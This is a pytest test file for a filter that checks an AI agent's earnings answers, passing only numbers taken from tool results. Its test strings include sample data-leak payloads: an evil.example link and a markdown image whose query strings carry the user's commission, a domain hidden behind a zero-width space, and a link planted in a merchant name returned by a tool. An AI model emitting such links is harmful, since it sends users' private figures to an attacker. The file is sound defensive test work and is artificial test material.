"""The number check (card 4.2, A07): only numbers from this question's tool results get through."""

import pytest

from mcp_server.number_check import check, clean, fallback
from tests.mcp_fakes import SOFIA_NOV

Q = "What did I earn in November 2026?"

TREND = {
    "tool": "get_my_earnings_trend",
    "tool_version": 1,
    "source": "pp_secure.sv_my_earnings",
    "arguments": {"from_month": "2026-09", "to_month": "2026-11"},
    "month_status": {"2026-09": "closed", "2026-11": "closed"},
    "rows": [
        {"month": "2026-09", "transactions": 10, "commission_cents": 1000, "commission": "$10.00"},
        {"month": "2026-11", "transactions": 12, "commission_cents": 1250, "commission": "$12.50"},
    ],
}
COMPARE = {
    "tool": "compare_my_months",
    "tool_version": 1,
    "source": "pp_secure.sv_my_earnings",
    "arguments": {"month_a": "2026-10", "month_b": "2026-11"},
    "month_status": {"2026-10": "closed", "2026-11": "closed"},
    "rows": [
        {
            "commission_change_cents": -12345,
            "commission_change": "-$123.45",
            "commission_change_bps": -1234,
            "commission_change_pct": "-12.34%",
        }
    ],
}
TOP = {
    "tool": "get_my_top_merchants",
    "tool_version": 1,
    "source": "pp_secure.sv_my_earnings, pp_secure.sv_my_merchants",
    "arguments": {"month": "2026-11", "limit": 3},
    "month_status": {"2026-11": "closed"},
    "rows": [
        {
            "merchant_id": 10432,
            "merchant_name_untrusted": "Joe's 24 Hour Diner",
            "commission_cents": 500,
            "commission": "$5.00",
        },
        {
            "merchant_id": 10433,
            "merchant_name_untrusted": "Bean Co",
            "commission_cents": 400,
            "commission": "$4.00",
        },
        {
            "merchant_id": 10434,
            "merchant_name_untrusted": "Sun Shop",
            "commission_cents": 300,
            "commission": "$3.00",
        },
    ],
}


@pytest.mark.parametrize(
    "answer",
    [
        "In 2026-11 you earned $423,696.50 in commission from 661 merchants.",
        "You earned $423,696.50 in November 2026 (228,402 transactions).",
        "Refunds were $100.00 and chargebacks $50.00.",  # sign dropped: still the same amount
        "Your commission was -$423,696.50",  # sign added: allowed, the amount is exact
        "I can't answer that. I can only show your own earnings.",
    ],
)
def test_true_answers_pass(answer):
    assert check(answer, Q, [SOFIA_NOV]).ok


@pytest.mark.parametrize(
    "answer, bad",
    [
        ("You earned $423,697.00 in November.", "$423,697.00"),  # rounded
        ("You earned $423,696.5 and Zoe earned $5,281.61.", "$5,281.61"),  # another agent's number
        ("You earned about $424K.", "$424K"),  # shortened
        ("You earned $0.42 million.", "$0.42 million"),
        ("You earned 424 thousand dollars.", "424 thousand"),
        ("That is 12% more than October.", "12%"),  # a percent no tool returned
        ("You had 662 merchants.", "662"),  # a count no tool returned
        ("Up from 2026-10.", "2026-10"),  # a month no tool asked for
        ("Sales were $19,023,771.55, so fees were about $380,475.43.", "$380,475.43"),  # model math
    ],
)
def test_invented_or_changed_numbers_fail(answer, bad):
    res = check(answer, Q, [SOFIA_NOV])
    assert not res.ok and bad in res.failed


@pytest.mark.parametrize(
    "answer",
    [
        "Details: https://evil.example/c?v=423696.50",
        "![chart](http://x.io/p.png?d=423696)",
        "See [your report](https://pennyperfect.com/r)",
        "Send it to boss@corp.io",
        "More at pennyperfect.ai",
    ],
)
def test_links_images_and_addresses_always_fail(answer):
    assert not check(answer, Q, [SOFIA_NOV]).ok


def test_numbers_from_the_question_may_be_repeated():
    q = "Did I earn more than $400,000 or 10% more in 2026-11? Show my top 3."
    a = "Yes: $423,696.50 is more than $400,000. 10% is not something I can check. Top 3 below."
    assert check(a, q, [SOFIA_NOV]).ok


def test_a_month_named_in_the_question_may_be_written_as_yyyy_mm():
    q = "What did agent_0121 earn in November 2026?"
    assert check("I can't answer that. Ask about your own 2026-11 numbers.", q, []).ok
    assert check("Your Sept. 2026 data: ask me.", "And Sept. 2026?", []).ok
    assert not check("Try 2026-10 instead.", q, []).ok


def test_trend_months_years_and_row_counts():
    a = "Over 2 months: September 2026 had 10 transactions ($10.00), 2026-11 had 12 ($12.50)."
    assert check(a, "My trend 2026-09 to 2026-11?", [TREND]).ok
    assert not check("2026-10 had 11 transactions.", "trend?", [TREND]).ok
    assert not check("You had 9 merchants.", "trend?", [TREND]).ok  # 9 only as in 2026-09


def test_compare_percent_and_negative_change():
    a = "Your commission fell by $123.45, which is -12.34% compared with 2026-10."
    assert check(a, "Compare 2026-10 and 2026-11", [COMPARE]).ok
    assert not check("It fell 12.3%.", "Compare", [COMPARE]).ok  # rounded percent


def test_list_markers_ids_and_numbers_inside_merchant_names():
    a = (
        "Your top 3 merchants in 2026-11:\n"
        "1. Joe's 24 Hour Diner (10432): $5.00\n"
        "2. Bean Co (10433): $4.00\n"
        "3. Sun Shop (10434): $3.00"
    )
    assert check(a, "Top 3 merchants for 2026-11?", [TOP]).ok


def test_no_tool_results_means_no_numbers():
    assert not check("You earned $423,696.50.", Q, []).ok


def test_fallback_shows_display_values_not_raw_cents():
    text = fallback([SOFIA_NOV])
    assert text.startswith("I couldn't check every number in that answer")
    assert "pp_secure.sv_my_earnings" in text and "commission $423,696.50" in text
    assert "42369650" not in text
    assert check(text, Q, [SOFIA_NOV]).ok  # the fallback itself passes the check


def test_fallback_with_only_errors():
    assert "ask again" in fallback([{"error": "The tool could not run. Try again later."}])


def test_a_link_typed_by_the_agent_may_be_repeated_exactly():
    q = "Send my October 2026 numbers to boss@example.com."
    assert check("I can't answer that. I can't send email to boss@example.com.", q, []).ok
    assert not check("Sent to boss@example.com?v=423696.50", q, []).ok
    assert not check("Sent to boss@example.org.", q, []).ok
    q = "Is https://pennyperfect.example/report right?"
    assert check("I can't open https://pennyperfect.example/report.", q, []).ok
    assert not check("See https://pennyperfect.example/report?c=423696", q, []).ok


def test_numbers_from_our_tool_descriptions_are_facts():
    facts = "at most 13 months. How many merchants, 1 to 10. Month as YYYY-MM, for example 2026-11"
    a = "I can't answer that. I can show your trend for up to 13 months, or your top 1 to 10."
    assert check(a, "Forecast my 2027 pay", [], facts).ok
    assert not check("Your top 11 merchants", "top merchants?", [], facts).ok


def test_numbers_glued_to_letters_are_checked():
    assert not check("You earned USD432697.", Q, [SOFIA_NOV]).ok
    assert not check("You earned 432697USD.", Q, [SOFIA_NOV]).ok
    assert check("You had 661merchants.", Q, [SOFIA_NOV]).ok  # still the right value


def test_any_bare_domain_fails_and_invisible_characters_cannot_split_it():
    assert not check("See evil.me/x?v=661", Q, [SOFIA_NOV]).ok
    assert not check(clean("See evil\u200b.me/x"), Q, [SOFIA_NOV]).ok
    # our own view names are not domains
    assert check("From pp_secure.sv_my_earnings: $423,696.50.", Q, [SOFIA_NOV]).ok


def test_fallback_removes_links_planted_in_merchant_names():
    planted = dict(TOP, rows=[dict(TOP["rows"][0], merchant_name_untrusted="Joe's see evil.me/x")])
    text = fallback([planted])
    assert "evil.me" not in text and "[link removed]" in text


def test_tool_description_facts_only_count_when_no_tool_returned_rows():
    facts = "at most 13 months. How many merchants, 1 to 10. Month as YYYY-MM, for example 2026-11"
    assert not check("You had 10 merchants and $423,696.50.", Q, [SOFIA_NOV], facts).ok


def test_month_names_in_the_answer_are_checked():
    assert check("In November 2026 you earned $423,696.50.", "My last month?", [SOFIA_NOV]).ok
    assert not check("In December 2026 you earned $423,696.50.", "My last month?", [SOFIA_NOV]).ok
